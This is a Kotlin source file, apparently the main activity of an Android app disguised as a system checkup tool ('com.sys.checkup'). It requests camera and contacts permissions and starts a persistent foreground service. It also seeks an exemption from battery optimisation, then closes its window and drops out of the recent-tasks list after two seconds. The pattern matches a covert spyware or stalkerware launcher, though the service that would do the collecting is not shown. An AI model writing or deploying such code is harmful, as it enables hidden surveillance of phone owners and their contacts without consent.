package com.sys.checkup

import android.Manifest
import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.provider.Settings
import androidx.activity.ComponentActivity
import androidx.activity.result.contract.ActivityResultContracts
import androidx.core.content.ContextCompat

class MainActivity : ComponentActivity() {

    private val perms = arrayOf(
        Manifest.permission.CAMERA,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.POST_NOTIFICATIONS
    )

    private val ask = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()) { go() }

    override fun onCreate(s: Bundle?) {
        super.onCreate(s)
        App.ctx = applicationContext
        ask.launch(perms)
    }

    private fun go() {
        runCatching { ContextCompat.startForegroundService(this, Intent(this, Svc::class.java)) }

        val pm = getSystemService(POWER_SERVICE) as PowerManager
        if (!pm.isIgnoringBatteryOptimizations(packageName)) {
            runCatching {
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + packageName)))
            }
        }

        Handler(Looper.getMainLooper()).postDelayed({ finishAndRemoveTask() }, 2000)
    }
}
